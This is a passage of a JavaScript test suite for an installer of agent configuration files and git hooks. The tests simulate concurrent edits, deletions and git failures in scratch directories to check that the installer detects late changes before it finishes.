  it('says nothing when the hook there is current', (t) => {
    const { main, wt } = withWorktree(t);
    git(main, 'checkout', '-q', '--detach', 'kit');
    for (const dir of [wt, main]) {
      const result = runInstaller(dir);
      assertDone(result);
      assert.match(result.stdout, /^skip core\.hooksPath \(already /m);
      assert.doesNotMatch(result.stdout, /^warning: /m);
      assert.deepEqual(aboveDone(result.stdout), []);
    }
  });
});

it('last write warning names the unprotected interval', t => {
  const result = install(t, scratch(t), { args: ['--help'] });
  assert.equal(result.status, 0);
  assert.match(result.stdout, /save.*between.*last.*existing file.*write.*lost.*no backup/i);
});

for (const [kind, path, edit, flags = ''] of [
  ['fresh', '.gitignore', '# late\n'],
  ['protected', '.gitignore', 'private/\n!private/\n', 'protected skip'],
  ['unchanged rerun', '.gitignore', '# late\n', 'again'],
  ['deletion', '.gitignore', null, 'skip'],
  ['symlink', '.gitignore', null, 'link'],
  ['Git error', '.gitignore', 'private/\n', 'error'],
  ['index failure', '.gitignore', '# late\n', 'collision'],
  ['valid edit', '.gitignore', '# late\nprivate/\n', 'valid'],
  ['workflow', 'docs/agents/workflow.md', '# late\n'],
  ['no-op workflow', 'docs/agents/workflow.md', '# late\n', 'again'],
  ['staffing', 'docs/agents/staffing.json', null],
  ['invalid staffing', 'docs/agents/staffing.json', '{}'],
  ['invalid settings', '.claude/settings.json', '{broken'],
  ['invalid instructions', 'AGENTS.md', '<!-- herdr-nakama:start -->\n'],
  ['changed hooks path', 'core.hooksPath', 'mine', 'again config'],
  ['manifest', '.herdr-nakama/manifest', null],
  ['version', '.herdr-nakama/version', null],
  ['instructions', 'AGENTS.md', '# late\n'],
  ['settings', '.claude/settings.json', '{}\n'],
  ['hook', 'scripts/hooks/pre-commit', null],
  ['skill', '.agents/skills/tdd/LICENSE', 'late'],
  ['alias', '.claude/skills/tdd', null],
]) {
  it('last tool read rechecks ' + kind, t => {
    const dir = scratch(t);
    if (flags.includes('again')) assertDone(install(t, dir));
    if (flags.includes('protected')) put(dir, path, 'private/\n');
    if (flags === 'collision') mkdirSync(join(dir, '.git/herdr-nakama-diff-index'));
    const script = join(dir, '.git/late.cjs');
    const file = join(dir, path);
    const fired = join(dir, '.git/fired');
    writeFileSync(script, `
      const fs = require('node:fs');
      const read = fs.readdirSync;
      fs.readdirSync = function(p, ...args) {
        if (p === ${JSON.stringify(dir)} && new Error().stack.includes('[stdin]') && !fs.existsSync(${JSON.stringify(fired)})) {
          const path = ${JSON.stringify(file)};
          const edit = ${JSON.stringify(edit)};
          if ('${flags}' === 'again config') require('node:child_process').execFileSync('git', ['-C', ${JSON.stringify(dir)}, 'config', '--local', 'core.hooksPath', edit]);
          else if (edit === null) fs.unlinkSync(path);
          else fs.writeFileSync(path, edit);
          if ('${flags}' === 'link') fs.symlinkSync('AGENTS.md', path);
          fs.writeFileSync(${JSON.stringify(fired)}, 'yes');
        }
        return read(p, ...args);
      };
    `);
    const bin = shimmed(t, flags === 'error' ? { git: `if [ "$5" = check-ignore ] && [ -f "${fired}" ]; then exit 2; fi` } : {});
    const result = runInstaller(dir, { args: flags.includes('skip') ? ['--skip-skills'] : ['--list'],
      env: { PATH: bin, NODE_OPTIONS: `--require="${script}"` } });
    assert.ok(existsSync(fired), result.stderr);
    if (flags === 'again config') assert.equal(spawnSync('git', ['config', '--get', path], { cwd: dir, encoding: 'utf8' }).stdout.trim(), edit);
    else if (flags === 'link') assert.ok(lstatSync(file).isSymbolicLink());
    else if (edit === null) assert.equal(lstatSync(file, { throwIfNoEntry: false }), undefined);
    else assert.equal(readFileSync(file, 'utf8'), edit);
    if (flags === 'valid') return assertDone(result);
    assertNotDone(result, path.includes('/skills/') ? 'tdd' : path);
    assert.doesNotMatch(result.stdout, /Nothing changed\.|Open each staffed harness/);
    if (path === '.gitignore') assert.match(result.stderr, /Before saving a handoff/);
    if (flags === 'error') assert.match(result.stderr, /cannot tell whether Git ignores/);
    if (edit === null || path.endsWith('workflow.md')) assert.ok(!written(result.stdout).includes(path));
  });
}
